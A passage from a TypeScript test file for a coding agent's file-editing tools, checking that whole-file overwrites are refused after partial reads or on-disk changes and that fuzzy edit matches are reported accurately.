  });

  it('lets the retry through once the model has seen the new content', async () => {
    const file = path.join(tmpRoot, 'app.ts');
    await fs.writeFile(file, 'one\n', 'utf-8');
    const tracker = new FileStateTracker();
    const ctx = makeCtx({ tracker });
    tracker.recordRead(file, 'one\n');
    await fs.writeFile(file, 'two\n', 'utf-8');

    await writeToFileTool.execute({ path: 'app.ts', content: 'three\n' }, ctx);
    const retry = await writeToFileTool.execute({ path: 'app.ts', content: 'three\n' }, ctx);

    expect(retry.isError).toBeUndefined();
    expect(await fs.readFile(file, 'utf-8')).toBe('three\n');
  });

  it('does not refuse a second write to a file the agent itself just wrote', async () => {
    // The watcher marks a path stale on the agent's OWN writes too, a debounce
    // after recordRead cleared the flag. Gating on the stale flag would refuse
    // a change nobody made, so the gate compares bytes.
    const file = path.join(tmpRoot, 'app.ts');
    await fs.writeFile(file, 'start\n', 'utf-8');
    const tracker = new FileStateTracker();
    const ctx = makeCtx({ tracker });
    tracker.recordRead(file, 'start\n');

    const first = await writeToFileTool.execute({ path: 'app.ts', content: 'a\n' }, ctx);
    expect(first.isError).toBeUndefined();
    tracker.markStale(file); // what the watcher does ~100ms later

    const second = await writeToFileTool.execute({ path: 'app.ts', content: 'b\n' }, ctx);
    expect(second.isError).toBeUndefined();
    expect(await fs.readFile(file, 'utf-8')).toBe('b\n');
  });
});

/**
 * A windowed read satisfied `hasBeenRead`, because the snapshot stores the
 * whole file whatever the model was shown. The read that produced that state
 * is the one this tool's own refusal message recommends:
 * `read_file(path, start_line: 1, end_line: 200)`.
 */
describe('a partial read is not a read of the whole file', () => {
  // Trailing `;` so a SEARCH for `line 7;` is unique — `line 7` alone is a
  // substring of `line 70`..`line 79`, which the matcher correctly refuses as
  // ambiguous.
  const BIG = Array.from({ length: 500 }, (_, i) => `line ${i + 1};`).join('\n');

  async function readWindow(
    tracker: FileStateTracker,
    args: Record<string, unknown>,
  ): Promise<string> {
    await fs.writeFile(path.join(tmpRoot, 'big.ts'), BIG, 'utf-8');
    const res = await readFileTool.execute({ path: 'big.ts', ...args }, makeCtx({ tracker }));
    expect(res.isError).toBeUndefined();
    return res.content;
  }

  it('says how much of the file it showed, even when the budget did not cut it', async () => {
    // 200 of 500 is inside the 500-line budget, so nothing was "truncated" —
    // and the model still saw a tenth of nothing telling it so.
    const out = await readWindow(new FileStateTracker(), { start_line: 1, end_line: 200 });
    expect(out).toContain('showing lines 1-200 of 500');
    expect(out).toContain('300 line(s) below');
    expect(out).toContain('start_line: 201');
  });

  it('names the lines above as well, for a window in the middle', async () => {
    const out = await readWindow(new FileStateTracker(), { start_line: 100, end_line: 150 });
    expect(out).toContain('showing lines 100-150 of 500');
    expect(out).toContain('99 line(s) above');
    expect(out).toContain('350 line(s) below');
  });

  it('says nothing extra when the window was the whole file', async () => {
    const small = 'a\nb\nc\n';
    await fs.writeFile(path.join(tmpRoot, 'small.ts'), small, 'utf-8');
    const res = await readFileTool.execute({ path: 'small.ts' }, makeCtx());
    expect(res.content).not.toContain('showing lines');
  });

  it('refuses a whole-file overwrite after a windowed read, and says what is at stake', async () => {
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'line 1\nline 2\n' },
      makeCtx({ tracker }),
    );
    expect(res.isError).toBe(true);
    expect(res.errorKind).toBe('refusal');
    expect(res.content).toMatch(/seen lines 1-200 of 500/);
    expect(res.content).toMatch(/replace_in_file/);

    // The 300 unseen lines are still on disk.
    expect(await fs.readFile(path.join(tmpRoot, 'big.ts'), 'utf-8')).toBe(BIG);
  });

  /**
   * And one edit in between does not disarm it.
   *
   * `replace_in_file` finishes by calling `recordRead(path, newContent)`,
   * whose own comment says a plain record "means the model has the whole
   * content: a write it issued, or a refusal that handed the file back". That
   * is true of `write_to_file`, which sends the whole file. It is NOT true of
   * a SEARCH/REPLACE edit: the model holds the window it read plus its own
   * blocks, and has still never seen the rest.
   *
   * The record wiped the window, so `seenExtent` answered null and the gate
   * had nothing to refuse on. Measured before the fix: read 500 of 900, one
   * successful replace, then a whole-file write of 38 characters — accepted,
   * and the 400 unseen lines were gone.
   */
  it('still refuses after an edit, which does not show the model the rest', async () => {
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });

    const edit = await replaceInFileTool.execute(
      {
        path: 'big.ts',
        diff: '<<<<<<< SEARCH\nline 7;\n=======\nline 7 EDITED;\n>>>>>>> REPLACE',
      },
      makeCtx({ tracker }),
    );
    expect(edit.isError, `the edit itself failed: ${edit.content}`).toBeUndefined();

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'line 1;\nline 2;\n' },
      makeCtx({ tracker }),
    );
    expect(res.isError, 'an edit disarmed the partial-read gate').toBe(true);
    expect(res.errorKind).toBe('refusal');
    expect(res.content).toMatch(/of 500/);

    // Everything the model never saw is still there.
    const onDisk = await fs.readFile(path.join(tmpRoot, 'big.ts'), 'utf-8');
    expect(onDisk).toContain('line 500;');
    expect(onDisk).toContain('line 7 EDITED;');
  });

  it('holds the gate on the user-edited apply too, which has its own write', async () => {
    // `replace_in_file` writes in two branches — the model's patch, and the
    // one the user rewrote in the overlay — and each records the tracker
    // itself. Only the first was ever driven, so the second could drift back
    // without a red test; mutation is what said so.
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });

    const edit = await replaceInFileTool.execute(
      {
        path: 'big.ts',
        diff: '<<<<<<< SEARCH\nline 7;\n=======\nline 7 EDITED;\n>>>>>>> REPLACE',
      },
      makeCtx({ tracker, approval: 'edit' }),
    );
    expect(edit.isError, `the edit itself failed: ${edit.content}`).toBeUndefined();

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'line 1;\n' },
      makeCtx({ tracker }),
    );
    expect(res.isError, 'the user-edited apply disarmed the gate').toBe(true);
    expect(await fs.readFile(path.join(tmpRoot, 'big.ts'), 'utf-8')).toContain('line 500;');
  });

  it('records an edit to a file that was read WHOLE, which has no window to keep', async () => {
    // The other branch of `recordEdit`. Skipping it there would leave the
    // snapshot stale and re-send the file on every later read — the cost the
    // unchanged-read notice exists to avoid.
    const small = Array.from({ length: 5 }, (_, i) => `line ${i + 1};`).join('\n');
    await fs.writeFile(path.join(tmpRoot, 'small.ts'), small, 'utf-8');
    const tracker = new FileStateTracker();
    await readFileTool.execute({ path: 'small.ts' }, makeCtx({ tracker }));

    await replaceInFileTool.execute(
      {
        path: 'small.ts',
        diff: '<<<<<<< SEARCH\nline 2;\n=======\nline 2 EDITED;\n>>>>>>> REPLACE',
      },
      makeCtx({ tracker }),
    );

    const abs = path.join(tmpRoot, 'small.ts');
    const current = await fs.readFile(abs, 'utf-8');
    expect(tracker.hasChangedSince(abs, current)).toBe(false);
    // And a whole-file write is still allowed: the model really has seen it all.
    const res = await writeToFileTool.execute(
      { path: 'small.ts', content: 'rewritten\n' },
      makeCtx({ tracker }),
    );
    expect(res.isError).toBeUndefined();
  });

  it('records the edit, so the next read is answered against the NEW bytes', async () => {
    // The window must survive; the CONTENT must not. Keeping the old snapshot
    // would make `hasChangedSince` true forever and re-send the file on every
    // read.
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });
    await replaceInFileTool.execute(
      {
        path: 'big.ts',
        diff: '<<<<<<< SEARCH\nline 7;\n=======\nline 7 EDITED;\n>>>>>>> REPLACE',
      },
      makeCtx({ tracker }),
    );
    const abs = path.join(tmpRoot, 'big.ts');
    const current = await fs.readFile(abs, 'utf-8');
    expect(tracker.hasChangedSince(abs, current)).toBe(false);
  });

  /**
   * The refusal names a way out. It has to WORK.
   *
   * Every window replaced the last one, so doing exactly what the message
   * says moved the record forward instead of growing it. Measured on a
   * 900-line file before the fix: read 1-500, "400 line(s) you have not
   * read", advice `start_line: 501`; read 501-900 and the same write is
   * refused again, now claiming 500 unread and advising `start_line: 901`,
   * which is past the end. The only way through was one explicit range over
   * the whole file — and for anything past MAX_WINDOW_LINES there is no such
   * range, so those files could never be rewritten at all.
   */
  it('opens once the model does what the refusal told it to do', async () => {
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });

    const first = await writeToFileTool.execute(
      { path: 'big.ts', content: 'rewritten\n' },
      makeCtx({ tracker }),
    );
    expect(first.isError).toBe(true);
    const advised = /start_line: (\d+)/.exec(first.content)?.[1];
    expect(advised, `no way out in: ${first.content}`).toBe('201');

    await readWindow(tracker, { start_line: Number(advised), end_line: 500 });

    const second = await writeToFileTool.execute(
      { path: 'big.ts', content: 'rewritten\n' },
      makeCtx({ tracker }),
    );
    expect(second.isError, `still refused: ${second.content}`).toBeUndefined();
    expect(await fs.readFile(path.join(tmpRoot, 'big.ts'), 'utf-8')).toBe('rewritten\n');
  });

  it('does not count a narrowing re-read as having seen less', async () => {
    // 1-200 then 100-150 left the gate claiming 449 of 500 lines unread,
    // after the model had been shown 200 of them.
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });
    await readWindow(tracker, { start_line: 100, end_line: 150 });

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'rewritten\n' },
      makeCtx({ tracker }),
    );
    expect(res.isError).toBe(true);
    expect(res.content).toMatch(/seen lines 1-200 of 500/);
    expect(res.content).toMatch(/start_line: 201/);
  });

  it('counts two disjoint windows as two, and points at the gap', async () => {
    // A range bounding both would claim the 199 lines between them had been
    // read, which is the unsafe direction for this guard.
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 100 });
    await readWindow(tracker, { start_line: 300, end_line: 400 });

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'rewritten\n' },
      makeCtx({ tracker }),
    );
    expect(res.isError).toBe(true);
    expect(res.content).toMatch(/201 of 500 line\(s\), in 2 pieces/);
    expect(res.content).toMatch(/discard the 299 line\(s\)/);
    expect(res.content).toMatch(/start_line: 101/);
  });

  it('sends the body for a range between two windows, not a notice', async () => {
    // The echo guard asks the same question and used to answer it with the
    // bounding range, so the gap read as "you already have this".
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 100 });
    await readWindow(tracker, { start_line: 300, end_line: 400 });

    await fs.writeFile(path.join(tmpRoot, 'big.ts'), BIG, 'utf-8');
    const res = await readFileTool.execute({ path: 'big.ts' }, makeCtx({ tracker }));
    expect(res.content).toContain('line 200;');
  });

  /**
   * A window drawn on bytes that no longer exist describes nothing.
   *
   * The partial-read gate sat ABOVE the changed-on-disk gate, so when both
   * applied the model was told about the old file. Measured: read 1-200 of a
   * 500-line file, let somebody else replace it with 40 lines, then write.
   * The refusal claimed "lines 1-200 of 500", "300 line(s) you have not read"
   * — it has now read none of them — and advised `start_line: 201`, which
   * against a 40-line file answers `start_line 201 is past the end`. A dead
   * end, with the gate that hands the current content back sitting one block
   * below, unreached.
   */
  it('reports the change, not a window from bytes that are gone', async () => {
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });

    const file = path.join(tmpRoot, 'big.ts');
    await fs.writeFile(file, 'theirs 1;\ntheirs 2;\n', 'utf-8');

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'mine\n' },
      makeCtx({ tracker }),
    );

    expect(res.isError).toBe(true);
    expect(res.content).toContain('changed on disk after you read it');
    expect(res.content, 'talks about the file that is gone').not.toMatch(/of 500/);
    // And it hands back what is actually there, so the next write can merge.
    expect(res.content).toContain('theirs 2;');
    expect(await fs.readFile(file, 'utf-8')).toBe('theirs 1;\ntheirs 2;\n');
  });

  it('tells a big changed file to be read AGAIN, not read first', async () => {
    // Past the inline ceiling there is no content to hand back, so the
    // sentence is all the model gets. "Read it first" is the other caller's
    // case and would be a lie here.
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });

    const file = path.join(tmpRoot, 'big.ts');
    const theirs = Array.from({ length: 500 }, (_, i) => `theirs ${i + 1};`).join('\n');
    await fs.writeFile(file, theirs, 'utf-8');

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'mine\n' },
      makeCtx({ tracker }),
    );

    expect(res.isError).toBe(true);
    expect(res.content).toContain('it changed on disk after you read it');
    expect(res.content).toContain('Read it again');
    expect(await fs.readFile(file, 'utf-8')).toBe(theirs);
  });

  it('allows the overwrite once the whole file has been read', async () => {
    const tracker = new FileStateTracker();
    await readWindow(tracker, {}); // 500 lines, inside the default budget

    const res = await writeToFileTool.execute(
      { path: 'big.ts', content: 'rewritten\n' },
      makeCtx({ tracker }),
    );
    expect(res.isError).toBeUndefined();
    expect(await fs.readFile(path.join(tmpRoot, 'big.ts'), 'utf-8')).toBe('rewritten\n');
  });

  it('a targeted replace_in_file is still allowed after a windowed read', async () => {
    const tracker = new FileStateTracker();
    await readWindow(tracker, { start_line: 1, end_line: 200 });

    const res = await replaceInFileTool.execute(
      { path: 'big.ts', diff: '<<<<<<< SEARCH\nline 7;\n=======\nline SEVEN;\n>>>>>>> REPLACE' },
      makeCtx({ tracker }),
    );
    expect(res.isError).toBeUndefined();
    const onDisk = await fs.readFile(path.join(tmpRoot, 'big.ts'), 'utf-8');
    expect(onDisk).toContain('line SEVEN;');
    expect(onDisk).toContain('line 500;'); // nothing else lost
  });
});

/**
 * The last rung of the match ladder replaces lines the model did not have.
 * `block-anchor` needs the first and last line to agree and only half the
 * middle; whatever else is in that span is inside the replacement. The note
 * that comes back is the only place that can say so — in bypass mode nobody
 * opens the diff — and it used to call this a whitespace difference.
 */
describe('replace_in_file says HOW a block matched, not just that it did', () => {
  const ONDISK = [
    'function greet(name) {',
    "  const greeting = 'hello';",
    "  const punctuation = '!';",
    '  return greeting + name + punctuation;',
    '}',
    '',
  ].join('\n');

  /** The model's copy, stale by one middle line — 2 of 3 middles still agree. */
  const STALE_SEARCH = [
    'function greet(name) {',
    "  const greeting = 'hello';",
    "  const punctuation = '?';",
    '  return greeting + name + punctuation;',
    '}',
  ].join('\n');

  const REPLACEMENT = ['function greet(name) {', "  return 'bye';", '}'].join('\n');

  async function editWith(search: string, replace: string): Promise<{ content: string; onDisk: string }> {
    const file = path.join(tmpRoot, 'g.ts');
    await fs.writeFile(file, ONDISK, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(file, ONDISK);
    const ctx = makeCtx({ tracker });

    const result = await replaceInFileTool.execute(
      { path: 'g.ts', diff: `<<<<<<< SEARCH\n${search}\n=======\n${replace}\n>>>>>>> REPLACE` },
      ctx,
    );
    expect(result.isError).toBeUndefined();
    return { content: result.content, onDisk: await fs.readFile(file, 'utf-8') };
  }

  it('warns when a block landed only on its first and last line', async () => {
    const { content, onDisk } = await editWith(STALE_SEARCH, REPLACEMENT);

    expect(content).toMatch(/only on their first and last line/i);
    expect(content).toMatch(/read it before editing it again/i);
    // Not the whitespace sentence: nothing here was a spacing difference.
    expect(content).not.toMatch(/whitespace or indentation/i);

    // And it really did replace the line the model never had.
    expect(ONDISK).toContain('punctuation');
    expect(onDisk).not.toContain('punctuation');
  });

  it('still calls a whitespace-only difference what it is', async () => {
    // Same text, indented differently — the model HAD these lines.
    const respaced = ONDISK.trimEnd()
      .split('\n')
      .map((l) => (l.startsWith('  ') ? `    ${l.trim()}` : l))
      .join('\n');

    const { content } = await editWith(respaced, REPLACEMENT);
    expect(content).toMatch(/whitespace or indentation/i);
    expect(content).not.toMatch(/first and last line/i);
  });

  it('says nothing at all when the block matched exactly', async () => {
    const { content } = await editWith(ONDISK.trimEnd(), REPLACEMENT);
    expect(content).not.toMatch(/whitespace or indentation/i);
    expect(content).not.toMatch(/first and last line/i);
  });
});
